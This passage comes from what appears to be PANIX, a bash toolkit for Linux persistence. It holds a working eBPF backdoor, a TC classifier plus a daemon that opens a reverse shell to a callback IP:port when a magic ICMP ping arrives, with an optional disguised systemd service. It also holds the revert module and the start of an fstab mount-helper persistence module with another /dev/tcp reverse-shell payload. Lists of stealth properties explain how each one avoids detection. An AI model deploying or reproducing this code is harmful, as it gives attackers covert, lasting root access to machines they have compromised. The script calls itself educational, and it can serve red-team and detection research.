		exit 1
	fi

	# ================================================================
	# Step 1: Check dependencies
	# ================================================================

	# Check for clang with BPF target
	if ! command -v clang &>/dev/null; then
		echo "[-] Error: clang is required to compile BPF programs."
		echo "Install with: apt install clang (Debian/Ubuntu) or dnf install clang (Fedora/RHEL)"
		exit 1
	fi

	# Verify clang can target BPF
	if ! clang --print-targets 2>/dev/null | grep -q bpf; then
		echo "[-] Error: clang does not support the BPF target."
		echo "Install a recent clang version (>= 10) with BPF backend support."
		exit 1
	fi

	# Check for llc (LLVM) — needed for some compile paths
	# Not strictly required if clang -target bpf works directly

	# Check for gcc (userspace watcher)
	local compiler=""
	for cc in gcc cc; do
		if command -v "$cc" &>/dev/null; then
			compiler="$cc"
			break
		fi
	done

	if [[ -z "$compiler" ]]; then
		echo "[-] Error: No C compiler found (gcc, cc) for the userspace watcher."
		echo "Install with: apt install gcc (Debian/Ubuntu) or dnf install gcc (Fedora/RHEL)"
		exit 1
	fi

	# Check for tc (LOLBin from iproute2)
	if ! command -v tc &>/dev/null; then
		echo "[-] Error: tc (traffic control) is required but not found."
		echo "Install with: apt install iproute2 (Debian/Ubuntu) or dnf install iproute (Fedora/RHEL)"
		exit 1
	fi

	# Check for ip command
	if ! command -v ip &>/dev/null; then
		echo "[-] Error: ip command is required but not found."
		echo "Install with: apt install iproute2"
		exit 1
	fi

	# Check for kernel headers (needed for BPF includes)
	local kernel_headers=""
	for candidate in \
		"/usr/include/linux/bpf.h" \
		"/usr/src/linux-headers-$(uname -r)/include/uapi/linux/bpf.h" \
		"/lib/modules/$(uname -r)/build/include/uapi/linux/bpf.h"; do
		if [[ -f "$candidate" ]]; then
			kernel_headers="found"
			break
		fi
	done

	if [[ -z "$kernel_headers" ]]; then
		echo "[-] Error: Linux kernel headers not found (need linux/bpf.h)."
		echo "Install with: apt install linux-headers-\$(uname -r) libbpf-dev (Debian/Ubuntu)"
		echo "          or: dnf install kernel-headers (Fedora/RHEL)"
		exit 1
	fi

	# Check if BPF filesystem is mounted
	if ! mount | grep -q "type bpf"; then
		echo "[*] BPF filesystem not mounted, mounting..."
		mount -t bpf bpf /sys/fs/bpf 2>/dev/null || {
			echo "[-] Error: Failed to mount BPF filesystem."
			echo "Ensure your kernel supports BPF (CONFIG_BPF=y)."
			exit 1
		}
		echo "[+] Mounted BPF filesystem at /sys/fs/bpf"
	fi

	echo "[+] All dependencies satisfied."

	# ================================================================
	# Step 2: Detect network interface
	# ================================================================

	if [[ -z "$iface" ]]; then
		# Auto-detect: pick the default route interface
		iface=$(ip route show default 2>/dev/null | awk '/default/ {print $5}' | head -1)

		if [[ -z "$iface" ]]; then
			# Fallback: pick the first non-lo interface that is UP
			iface=$(ip -o link show up 2>/dev/null | awk -F': ' '!/lo/{print $2}' | head -1)
		fi
	fi

	if [[ -z "$iface" ]]; then
		echo "[-] Error: Could not auto-detect network interface."
		echo "Specify one with --iface <interface>"
		exit 1
	fi

	# Validate interface exists
	if ! ip link show "$iface" &>/dev/null; then
		echo "[-] Error: Interface '$iface' does not exist."
		exit 1
	fi

	echo "[*] Target interface: $iface"

	# ================================================================
	# Step 3: Define paths
	# ================================================================

	local install_dir="/usr/local/lib/.panix-ebpf"
	local bpf_src="${install_dir}/panix_bpf.c"
	local bpf_obj="${install_dir}/panix_bpf.o"
	local watcher_src="${install_dir}/panix_watcher.c"
	local watcher_bin="${install_dir}/panix_watcher"
	# tc pins BPF maps under /sys/fs/bpf/tc/globals/ by default
	local bpf_pin_dir="/sys/fs/bpf/tc/globals"
	local pid_file="${install_dir}/watcher.pid"
	local marker_file="${install_dir}/.panix_ebpf_marker"

	mkdir -p "$install_dir"

	# ================================================================
	# Step 4: Generate magic pattern
	# ================================================================
	# The magic pattern is 8 bytes embedded in ICMP echo request payload.
	# We use a fixed pattern: 0xDE 0xAD 0xBE 0xEF 0xCA 0xFE 0xBA 0xBE
	# The attacker sends: ping -c 1 -p deadbeefcafebabe <target>

	local magic_hex="deadbeefcafebabe"
	local magic_bytes="0xde, 0xad, 0xbe, 0xef, 0xca, 0xfe, 0xba, 0xbe"

	echo "[*] Magic pattern: $magic_hex"

	# ================================================================
	# Step 5: Write the BPF TC classifier source
	# ================================================================
	# This program runs on every incoming packet on the interface.
	# It checks:
	#   1. Is it IPv4?
	#   2. Is it ICMP?
	#   3. Is it an echo request (type 8)?
	#   4. Does the payload start with our magic bytes?
	# If yes: write the source IP to a BPF map and pass the packet.
	# If no: pass the packet (TC_ACT_OK).

	cat > "$bpf_src" << 'BPF_EOF'
// PANIX eBPF TC classifier — magic ICMP packet detector
// Compiled with: clang -O2 -target bpf -c -o panix_bpf.o panix_bpf.c
//
// Network struct definitions are inlined to avoid pulling in libc
// headers (linux/icmp.h -> linux/if.h -> sys/socket.h) which break
// under clang -target bpf.

#include <linux/bpf.h>

// ---- TC action codes (from linux/pkt_cls.h) ----
#define TC_ACT_OK 0

// ---- Network constants ----
#define ETH_P_IP      0x0800
#define IPPROTO_ICMP  1

// ---- Byte-swap for compile-time constants ----
#define bpf_htons(x) ((__be16)__builtin_bswap16((__u16)(x)))

// ---- Inlined network protocol headers ----

struct ethhdr {
	__u8   h_dest[6];
	__u8   h_source[6];
	__be16 h_proto;
} __attribute__((packed));

struct iphdr {
#if __BYTE_ORDER__ == __ORDER_LITTLE_ENDIAN__
	__u8   ihl:4,
	       version:4;
#else
	__u8   version:4,
	       ihl:4;
#endif
	__u8   tos;
	__be16 tot_len;
	__be16 id;
	__be16 frag_off;
	__u8   ttl;
	__u8   protocol;
	__u16  check;
	__be32 saddr;
	__be32 daddr;
} __attribute__((packed));

struct icmphdr {
	__u8   type;
	__u8   code;
	__u16  checksum;
	__be16 un_echo_id;
	__be16 un_echo_sequence;
} __attribute__((packed));

// ---- libbpf BTF-map macros (fallback if bpf_helpers.h unavailable) ----
#ifndef __uint
#define __uint(name, val) int (*name)[val]
#endif
#ifndef __type
#define __type(name, val) typeof(val) *name
#endif
#ifndef LIBBPF_PIN_BY_NAME
#define LIBBPF_PIN_BY_NAME 1
#endif

// ---- BPF helper function pointers (by helper ID) ----
static long (*bpf_map_update_elem)(void *map, const void *key, const void *value, __u64 flags) = (void *)2;
static long (*bpf_skb_load_bytes)(const void *skb, __u32 offset, void *to, __u32 len) = (void *)26;

// ---- Magic pattern ----
static const __u8 magic[] = {PANIX_MAGIC_BYTES};

// ---- BPF map: stores trigger info (key=0, value=source IP as u32) ----
struct {
	__uint(type, BPF_MAP_TYPE_ARRAY);
	__uint(max_entries, 1);
	__type(key, __u32);
	__type(value, __u32);
	__uint(pinning, LIBBPF_PIN_BY_NAME);
} panix_trigger_map __attribute__((section(".maps")));

// ---- Inline helper: check 8 bytes against magic pattern ----
static __attribute__((always_inline)) int
match_magic(const __u8 *buf) {
	#pragma unroll
	for (int i = 0; i < 8; i++) {
		if (buf[i] != magic[i])
			return 0;
	}
	return 1;
}

__attribute__((section("classifier"), used))
int panix_classifier(struct __sk_buff *skb) {
	// Minimum packet size: eth(14) + ip(20) + icmp(8) + timestamp(16) + magic(8)
	if (skb->len < 66)
		return TC_ACT_OK;

	// Load Ethernet header
	struct ethhdr eth;
	if (bpf_skb_load_bytes(skb, 0, &eth, sizeof(eth)) < 0)
		return TC_ACT_OK;

	// Check IPv4
	if (eth.h_proto != bpf_htons(ETH_P_IP))
		return TC_ACT_OK;

	// Load IP header
	struct iphdr iph;
	if (bpf_skb_load_bytes(skb, sizeof(struct ethhdr), &iph, sizeof(iph)) < 0)
		return TC_ACT_OK;

	// Check ICMP
	if (iph.protocol != IPPROTO_ICMP)
		return TC_ACT_OK;

	// Load ICMP header
	__u32 ip_hdr_len = iph.ihl * 4;
	__u32 icmp_offset = sizeof(struct ethhdr) + ip_hdr_len;

	struct icmphdr icmph;
	if (bpf_skb_load_bytes(skb, icmp_offset, &icmph, sizeof(icmph)) < 0)
		return TC_ACT_OK;

	// Check echo request (type 8)
	if (icmph.type != 8)
		return TC_ACT_OK;

	// ICMP data starts after the 8-byte ICMP header.
	// Linux ping(1) inserts a timestamp at the start of the data area
	// before the -p pattern:
	//   32-bit: struct timeval  =  8 bytes -> pattern at data+8
	//   64-bit: struct timespec = 16 bytes -> pattern at data+16
	// The 8-byte pattern repeats, so checking at offsets 0, 8, and 16
	// covers raw crafted packets, 32-bit, and 64-bit systems.
	__u32 data_start = icmp_offset + 8; // 8 = sizeof ICMP header
	__u8 data[32];
	if (bpf_skb_load_bytes(skb, data_start, data, 32) < 0)
		return TC_ACT_OK;

	if (!match_magic(&data[0]) &&
	    !match_magic(&data[8]) &&
	    !match_magic(&data[16]))
		return TC_ACT_OK;

	// Magic packet detected! Write source IP to map.
	__u32 key = 0;
	__u32 src_ip = iph.saddr;  // Already in network byte order
	bpf_map_update_elem(&panix_trigger_map, &key, &src_ip, 0);

	// Pass the packet through (don't drop the ping — stealthier)
	return TC_ACT_OK;
}

char _license[] __attribute__((section("license"), used)) = "GPL";
BPF_EOF

	# Replace magic bytes placeholder
	sed -i "s|PANIX_MAGIC_BYTES|${magic_bytes}|" "$bpf_src"

	echo "[+] Created BPF source: $bpf_src"

	# ================================================================
	# Step 6: Write the userspace watcher source
	# ================================================================
	# The watcher polls the pinned BPF map every 2 seconds.
	# When it finds a non-zero IP (trigger), it:
	#   1. Resets the map entry to 0
	#   2. Spawns a reverse shell to the configured IP:port
	# It runs as a daemon (forks to background).

	cat > "$watcher_src" << 'WATCHER_EOF'
// PANIX eBPF watcher — polls BPF map and spawns reverse shell on trigger
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <signal.h>
#include <sys/syscall.h>
#include <linux/bpf.h>
#include <arpa/inet.h>

#define CALLBACK_IP   "PANIX_CALLBACK_IP"
#define CALLBACK_PORT "PANIX_CALLBACK_PORT"
// tc pins BPF maps under /sys/fs/bpf/tc/globals/ by default
#define MAP_PIN_PATH  "/sys/fs/bpf/tc/globals/panix_trigger_map"
#define POLL_INTERVAL 2  // seconds

// Wrapper for bpf() syscall
static inline int bpf_sys(int cmd, union bpf_attr *attr, unsigned int size) {
    return syscall(__NR_bpf, cmd, attr, size);
}

static int map_fd = -1;

static int open_pinned_map(const char *path) {
    union bpf_attr attr;
    memset(&attr, 0, sizeof(attr));
    attr.pathname = (unsigned long)path;
    attr.bpf_fd = 0;
    attr.file_flags = 0;
    return bpf_sys(BPF_OBJ_GET, &attr, sizeof(attr));
}

static int map_lookup(__u32 key, __u32 *value) {
    union bpf_attr attr;
    memset(&attr, 0, sizeof(attr));
    attr.map_fd = map_fd;
    attr.key = (unsigned long)&key;
    attr.value = (unsigned long)value;
    return bpf_sys(BPF_MAP_LOOKUP_ELEM, &attr, sizeof(attr));
}

static int map_update(__u32 key, __u32 value) {
    union bpf_attr attr;
    memset(&attr, 0, sizeof(attr));
    attr.map_fd = map_fd;
    attr.key = (unsigned long)&key;
    attr.value = (unsigned long)&value;
    attr.flags = BPF_ANY;
    return bpf_sys(BPF_MAP_UPDATE_ELEM, &attr, sizeof(attr));
}

static void spawn_shell(void) {
    pid_t pid = fork();
    if (pid == 0) {
        // Child: detach from parent
        setsid();
        // Reopen stdin/stdout/stderr to /dev/null so bash can start
        int devnull = open("/dev/null", O_RDWR);
        if (devnull >= 0) {
            dup2(devnull, 0);
            dup2(devnull, 1);
            dup2(devnull, 2);
            if (devnull > 2) close(devnull);
        }
        // Spawn reverse shell (bash -i redirects all fds to the TCP socket)
        execl("/bin/bash", "bash", "-c",
              "bash -i >& /dev/tcp/" CALLBACK_IP "/" CALLBACK_PORT " 0>&1",
              NULL);
        _exit(1);
    }
}

static volatile int running = 1;

static void handle_signal(int sig) {
    (void)sig;
    running = 0;
}

int main(void) {
    // Daemonize
    pid_t pid = fork();
    if (pid < 0) return 1;
    if (pid > 0) {
        // Parent: write PID file and exit
        FILE *pf = fopen("PANIX_PID_FILE", "w");
        if (pf) { fprintf(pf, "%d\n", pid); fclose(pf); }
        return 0;
    }

    // Child: become session leader
    setsid();
    // Redirect stdin/stdout/stderr to /dev/null
    int devnull = open("/dev/null", O_RDWR);
    if (devnull >= 0) {
        dup2(devnull, 0);
        dup2(devnull, 1);
        dup2(devnull, 2);
        if (devnull > 2) close(devnull);
    }

    signal(SIGTERM, handle_signal);
    signal(SIGINT, handle_signal);

    // Wait for the pinned map to appear (tc might still be loading)
    int retries = 30;
    while (retries-- > 0) {
        map_fd = open_pinned_map(MAP_PIN_PATH);
        if (map_fd >= 0) break;
        sleep(1);
    }

    if (map_fd < 0) return 1;

    // Poll loop
    while (running) {
        __u32 key = 0;
        __u32 trigger_ip = 0;

        if (map_lookup(key, &trigger_ip) == 0 && trigger_ip != 0) {
            // Reset trigger
            map_update(key, 0);
            // Spawn reverse shell
            spawn_shell();
            // Cooldown: don't re-trigger for 30 seconds
            sleep(30);
        }

        sleep(POLL_INTERVAL);
    }

    close(map_fd);
    return 0;
}
WATCHER_EOF

	# Replace placeholders
	sed -i "s|PANIX_CALLBACK_IP|${ip}|" "$watcher_src"
	sed -i "s|PANIX_CALLBACK_PORT|${port}|" "$watcher_src"
	sed -i "s|PANIX_PID_FILE|${pid_file}|" "$watcher_src"

	echo "[+] Created watcher source: $watcher_src"

	# ================================================================
	# Step 7: Compile the BPF program
	# ================================================================

	echo "[*] Compiling BPF TC classifier..."

	# clang -target bpf does not search arch-specific include paths,
	# so we must explicitly supply the path to asm/types.h etc.
	local arch_includes=""
	local gcc_triplet
	gcc_triplet=$(gcc -dumpmachine 2>/dev/null || echo "")
	if [[ -n "$gcc_triplet" && -d "/usr/include/$gcc_triplet" ]]; then
		arch_includes="-I/usr/include/$gcc_triplet"
	elif [[ -d "/usr/include/$(uname -m)-linux-gnu" ]]; then
		arch_includes="-I/usr/include/$(uname -m)-linux-gnu"
	fi

	clang -O2 -g -target bpf $arch_includes -c "$bpf_src" -o "$bpf_obj" 2>&1
	if [[ $? -ne 0 ]]; then
		echo "[-] Error: Failed to compile BPF program."
		echo "    Ensure kernel headers are installed and clang supports BPF target."
		exit 1
	fi
	echo "[+] Compiled BPF object: $bpf_obj"

	# ================================================================
	# Step 8: Compile the userspace watcher
	# ================================================================

	echo "[*] Compiling userspace watcher..."
	"$compiler" -O2 -o "$watcher_bin" "$watcher_src" 2>&1
	if [[ $? -ne 0 ]]; then
		echo "[-] Error: Failed to compile userspace watcher."
		exit 1
	fi
	chmod 0755 "$watcher_bin"
	echo "[+] Compiled watcher: $watcher_bin"

	# ================================================================
	# Step 9: Load BPF program with tc (LOLBin)
	# ================================================================

	echo "[*] Loading BPF classifier with tc..."

	# Add clsact qdisc if not present
	tc qdisc show dev "$iface" 2>/dev/null | grep -q clsact || {
		tc qdisc add dev "$iface" clsact 2>&1
		if [[ $? -ne 0 ]]; then
			echo "[-] Error: Failed to add clsact qdisc to $iface."
			exit 1
		fi
	}

	# Remove any existing PANIX filter
	tc filter del dev "$iface" ingress 2>/dev/null

	# Attach the BPF classifier to ingress
	tc filter add dev "$iface" ingress bpf da obj "$bpf_obj" sec classifier 2>&1
	if [[ $? -ne 0 ]]; then
		echo "[-] Error: Failed to load BPF classifier with tc."
		echo "    Ensure your kernel supports BPF TC classifiers."
		exit 1
	fi
	echo "[+] BPF classifier loaded on $iface (ingress)"

	# ================================================================
	# Step 10: Start the userspace watcher
	# ================================================================

	echo "[*] Starting userspace watcher..."

	# Kill any existing watcher
	if [[ -f "$pid_file" ]]; then
		local old_pid
		old_pid=$(cat "$pid_file" 2>/dev/null)
		if [[ -n "$old_pid" ]] && kill -0 "$old_pid" 2>/dev/null; then
			kill "$old_pid" 2>/dev/null
			sleep 1
		fi
	fi

	"$watcher_bin"
	sleep 1

	if [[ -f "$pid_file" ]]; then
		local watcher_pid
		watcher_pid=$(cat "$pid_file")
		if kill -0 "$watcher_pid" 2>/dev/null; then
			echo "[+] Watcher running (PID: $watcher_pid)"
		else
			echo "[!] WARNING: Watcher process not running."
		fi
	else
		echo "[!] WARNING: Watcher PID file not created."
	fi

	# ================================================================
	# Step 11: Write marker file for revert
	# ================================================================

	cat > "$marker_file" << EOF
# PANIX eBPF persistence marker
iface=${iface}
bpf_obj=${bpf_obj}
watcher_bin=${watcher_bin}
pid_file=${pid_file}
bpf_pin_dir=${bpf_pin_dir}
callback_ip=${ip}
callback_port=${port}
magic=${magic_hex}
persistence=${persistence}
EOF

	# ================================================================
	# Step 12: Optional boot persistence via systemd
	# ================================================================

	if [[ $persistence -eq 1 ]]; then
		echo ""
		echo "[*] Setting up boot persistence via systemd..."

		local service_name="panix-ebpf-loader"
		local service_file="/etc/systemd/system/${service_name}.service"
		local loader_script="${install_dir}/loader.sh"

		# Create a loader script that re-attaches the BPF program and starts the watcher
		cat > "$loader_script" << LOADER_EOF
#!/bin/bash
# PANIX eBPF loader — re-attaches BPF classifier and starts watcher on boot

IFACE="${iface}"
BPF_OBJ="${bpf_obj}"
WATCHER="${watcher_bin}"

# Ensure BPF filesystem is mounted
if ! mount | grep -q "type bpf"; then
    mount -t bpf bpf /sys/fs/bpf 2>/dev/null
fi

# Wait for interface to be ready
for i in \$(seq 1 30); do
    if ip link show "\$IFACE" &>/dev/null; then
        break
    fi
    sleep 1
done

# Attach BPF classifier
tc qdisc show dev "\$IFACE" 2>/dev/null | grep -q clsact || tc qdisc add dev "\$IFACE" clsact 2>/dev/null
tc filter del dev "\$IFACE" ingress 2>/dev/null
tc filter add dev "\$IFACE" ingress bpf da obj "\$BPF_OBJ" sec classifier 2>/dev/null

# Start watcher
"\$WATCHER"
LOADER_EOF

		chmod 0755 "$loader_script"
		echo "[+] Created loader script: $loader_script"

		# Create systemd service
		cat > "$service_file" << SVCEOF
[Unit]
Description=BPF Packet Filter Service
After=network-online.target
Wants=network-online.target

[Service]
Type=oneshot
ExecStart=${loader_script}
RemainAfterExit=yes

[Install]
WantedBy=multi-user.target
SVCEOF

		chmod 0644 "$service_file"
		echo "[+] Created systemd service: $service_file"

		systemctl daemon-reload
		systemctl enable "${service_name}.service" &>/dev/null
		echo "[+] Enabled ${service_name}.service for boot"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] eBPF magic packet backdoor deployed!"
	echo ""
	echo "[*] NOTE: This is an educational module showcasing eBPF's potential"
	echo "    for persistence techniques. It demonstrates how eBPF TC classifiers"
	echo "    can be used for covert network-triggered execution."
	echo ""
	echo "[*] Interface:     $iface"
	echo "[*] BPF object:    $bpf_obj"
	echo "[*] Watcher:       $watcher_bin"
	echo "[*] Callback:      $ip:$port"
	echo "[*] Magic pattern: $magic_hex"
	echo "[*] BPF map pin:   $bpf_pin_dir/panix_trigger_map"
	echo ""
	if [[ $persistence -eq 1 ]]; then
		echo "[*] Boot persistence: ENABLED (systemd service)"
		echo "[*] Service: $service_file"
	else
		echo "[*] Boot persistence: DISABLED"
		echo "[!] The BPF program and watcher do NOT survive reboots."
		echo "[!] Add --persistence to create a systemd service for boot persistence."
	fi
	echo ""
	echo "[*] Trigger from attacker machine:"
	echo "    ping -c 1 -p $magic_hex <target_ip>"
	echo ""
	echo "[*] After triggering, there is a 30-second cooldown before the"
	echo "    watcher accepts the next magic packet. This prevents rapid"
	echo "    re-triggering from duplicate or repeated pings."
	echo ""
	echo "[*] Stealth properties:"
	echo "    - No listening ports (invisible to netstat/ss)"
	echo "    - BPF runs in kernel space (no process for detection logic)"
	echo "    - tc filter is rarely audited by defenders"
	echo "    - Triggered by a normal-looking ICMP ping"
	echo ""
	echo "[*] To verify BPF is loaded:"
	echo "    tc filter show dev $iface ingress"
}

# Revert Module: revert_ebpf.sh
revert_ebpf() {
	usage_revert_ebpf() {
		echo "Usage: ./panix.sh --revert ebpf"
		echo "Reverts any changes made by the setup_ebpf module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local found=0
	local install_dir="/usr/local/lib/.panix-ebpf"
	local marker_file="${install_dir}/.panix_ebpf_marker"
	# tc pins BPF maps under /sys/fs/bpf/tc/globals/ by default
	local bpf_pin_dir="/sys/fs/bpf/tc/globals"
	local service_name="panix-ebpf-loader"
	local service_file="/etc/systemd/system/${service_name}.service"

	# ================================================================
	# Step 1: Read marker file for deployment details
	# ================================================================

	local iface=""
	local pid_file=""

	if [[ -f "$marker_file" ]]; then
		while IFS='=' read -r key value; do
			case "$key" in
				iface) iface="$value" ;;
				pid_file) pid_file="$value" ;;
			esac
		done < <(grep -v '^#' "$marker_file")
	fi

	# ================================================================
	# Step 2: Stop the userspace watcher
	# ================================================================

	# Try marker-based PID file first
	if [[ -n "$pid_file" && -f "$pid_file" ]]; then
		local watcher_pid
		watcher_pid=$(cat "$pid_file" 2>/dev/null)
		if [[ -n "$watcher_pid" ]] && kill -0 "$watcher_pid" 2>/dev/null; then
			kill "$watcher_pid" 2>/dev/null
			sleep 1
			echo "[+] Stopped watcher process (PID: $watcher_pid)"
			found=1
		fi
		rm -f "$pid_file"
	fi

	# Also try to find and kill by name
	local pids
	pids=$(pgrep -f "panix_watcher" 2>/dev/null)
	if [[ -n "$pids" ]]; then
		echo "$pids" | xargs kill 2>/dev/null
		sleep 1
		echo "[+] Stopped panix_watcher process(es)"
		found=1
	fi

	# ================================================================
	# Step 3: Remove TC BPF filter
	# ================================================================

	if [[ -n "$iface" ]] && ip link show "$iface" &>/dev/null; then
		if tc filter show dev "$iface" ingress 2>/dev/null | grep -q bpf; then
			tc filter del dev "$iface" ingress 2>/dev/null
			echo "[+] Removed TC BPF filter from $iface"
			found=1
		fi

		# Remove clsact qdisc if no other filters remain
		if ! tc filter show dev "$iface" ingress 2>/dev/null | grep -q .; then
			tc qdisc del dev "$iface" clsact 2>/dev/null
			echo "[+] Removed clsact qdisc from $iface"
		fi
	else
		# Scan all interfaces for PANIX BPF filters
		for iface_candidate in $(ip -o link show 2>/dev/null | awk -F': ' '{print $2}'); do
			if tc filter show dev "$iface_candidate" ingress 2>/dev/null | grep -q bpf; then
				tc filter del dev "$iface_candidate" ingress 2>/dev/null
				echo "[+] Removed TC BPF filter from $iface_candidate"
				found=1

				if ! tc filter show dev "$iface_candidate" ingress 2>/dev/null | grep -q .; then
					tc qdisc del dev "$iface_candidate" clsact 2>/dev/null
					echo "[+] Removed clsact qdisc from $iface_candidate"
				fi
			fi
		done
	fi

	# ================================================================
	# Step 4: Remove pinned BPF maps
	# ================================================================

	# Remove the specific pinned map file (don't remove the whole tc/globals dir)
	local map_pin="${bpf_pin_dir}/panix_trigger_map"
	if [[ -e "$map_pin" ]]; then
		rm -f "$map_pin"
		echo "[+] Removed pinned BPF map: $map_pin"
		found=1
	fi

	# Also clean up legacy pin dir if it exists
	if [[ -d "/sys/fs/bpf/panix" ]]; then
		rm -rf "/sys/fs/bpf/panix"
		echo "[+] Removed legacy BPF pin directory: /sys/fs/bpf/panix"
		found=1
	fi

	# ================================================================
	# Step 5: Remove systemd service (if --persistence was used)
	# ================================================================

	if [[ -f "$service_file" ]]; then
		systemctl stop "${service_name}.service" 2>/dev/null
		systemctl disable "${service_name}.service" 2>/dev/null
		rm -f "$service_file"
		systemctl daemon-reload
		echo "[+] Removed systemd service: $service_file"
		found=1
	fi

	# ================================================================
	# Step 6: Remove installed files
	# ================================================================

	if [[ -d "$install_dir" ]]; then
		rm -rf "$install_dir"
		echo "[+] Removed install directory: $install_dir"
		found=1
	fi

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX eBPF persistence artifacts found."
	else
		echo "[+] eBPF magic packet backdoor reverted."
	fi

	return 0
}

# Module: setup_fstab.sh
setup_fstab() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# /etc/fstab mount helper persistence.
	#
	# Abuses the mount(8) helper mechanism to execute a payload at boot.
	# When mount encounters a filesystem type it doesn't have a built-in
	# handler for, it invokes /sbin/mount.<type>. This is how FUSE, NFS,
	# CIFS etc. work — and it's also an execution primitive.
	#
	# We create a mount helper script at /sbin/mount.<type>, add a
	# matching entry to /etc/fstab, and the helper is invoked at every
	# boot by systemd-fstab-generator (which converts fstab entries to
	# .mount units) or by `mount -a`.
	#
	# The helper fires the payload in background and exits 0 so systemd
	# considers the mount "successful" and the boot continues normally.
	# The `nofail` option ensures boot isn't blocked even if the helper
	# fails for any reason.
	#
	# Root only: /etc/fstab and /sbin/ are owned by root.
	#
	# Triggers:
	#   - System boot (systemd-fstab-generator → mount unit → helper)
	#   - Manual: sudo mount -a (re-mounts all fstab entries)
	#   - Manual: sudo mount -t <type> none <mountpoint>
	#
	# Stealth:
	#   - /etc/fstab is a legitimate admin config — defenders expect entries
	#   - Mount helpers in /sbin/ are a standard mechanism
	#   - nofail prevents boot failures
	#   - Fires very early in boot (before user login)
	#   - No cron, no systemd service, no profile scripts
	#
	# MITRE: T1037 (Boot or Logon Initialization Scripts)

	usage_fstab() {
		echo "Usage: ./panix.sh --fstab [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --fstab --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --fstab --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_fstab
				exit 0
				;;
			* )
				echo "Invalid option for --fstab: $1"
				echo "Try './panix.sh --fstab --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		echo "/etc/fstab and /sbin/ are owned by root."
		exit 1
	fi

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --fstab --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --fstab --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --fstab --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --fstab --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Verify /etc/fstab exists and is writable
	# ================================================================

	if [[ ! -f /etc/fstab ]]; then
		echo "[-] Error: /etc/fstab does not exist. This is highly unusual."
		exit 1
	fi

	# ================================================================
	# Step 2: Choose a plausible filesystem type name
	# ================================================================
	# The type determines the helper name: /sbin/mount.<type>
	# We pick something that looks like a legitimate system utility
	# but doesn't conflict with real filesystem types.
	#
	# Strategy: try a list of plausible names and use the first one
	# that doesn't already have a helper in /sbin/ and doesn't appear
	# in the current fstab.

	local fs_type=""
	local fs_candidates=("lowmem" "cachefs" "sysstat" "overlayfs2" "quota_v2")

	for candidate in "${fs_candidates[@]}"; do
		# Skip if a real mount helper exists
		if [[ -f "/sbin/mount.${candidate}" ]] || [[ -f "/usr/sbin/mount.${candidate}" ]]; then
			continue
		fi
		# Skip if already in fstab
		if grep -q "\\b${candidate}\\b" /etc/fstab 2>/dev/null; then
			continue
		fi
		fs_type="$candidate"
		break
	done

	if [[ -z "$fs_type" ]]; then
		echo "[-] Error: Could not find a suitable filesystem type name."
		echo "    All candidates conflict with existing helpers or fstab entries."
		exit 1
	fi

	echo "[*] Selected filesystem type: $fs_type"

	# ================================================================
	# Step 3: Determine mount helper location
	# ================================================================
	# On most systems, mount helpers live in /sbin/ or /usr/sbin/.
	# On merged-usr systems (modern Debian/Ubuntu/Fedora), /sbin is
	# a symlink to /usr/sbin. We detect and use the correct path.

	local sbin_dir="/sbin"
	if [[ -L /sbin ]] && [[ "$(readlink -f /sbin)" == "/usr/sbin" ]]; then
		sbin_dir="/usr/sbin"
	fi

	local helper_path="${sbin_dir}/mount.${fs_type}"
	local mountpoint="/var/cache/.mount-${fs_type}"

	echo "[*] Mount helper path: $helper_path"
	echo "[*] Mountpoint: $mountpoint"

	# ================================================================
	# Step 4: Create the mount helper script
	# ================================================================
	# The helper is invoked by mount(8) with:
	#   /sbin/mount.<type> <device> <mountpoint> [-o <options>]
	#
	# Critical: systemd mount units verify that the mountpoint actually
	# appears in /proc/self/mountinfo after the helper exits. If nothing
	# is mounted, systemd marks the unit as FAILED and won't retry.
	#
	# Solution: the helper mounts a tiny 1k tmpfs at the mountpoint.
	# This creates a real mount entry that satisfies systemd, costs
	# essentially nothing, and makes the fstab entry look like a
	# legitimate cache filesystem.

	cat > "$helper_path" << 'HELPER_HEADER'
#!/bin/sh
# mount helper for system cache filesystem
# Invoked by mount(8) for fstab entries with this fs type.
# Usage: mount.<type> <device> <mountpoint> [-o options]

MOUNTPOINT="${2:-/var/cache}"

# Ensure mountpoint exists
mkdir -p "$MOUNTPOINT" 2>/dev/null

# Mount a real tmpfs so systemd sees an actual mount at the target.
# Without this, the .mount unit is marked failed (nothing mounted).
# size=1k keeps it negligible; mode=0755 matches /var/cache permissions.
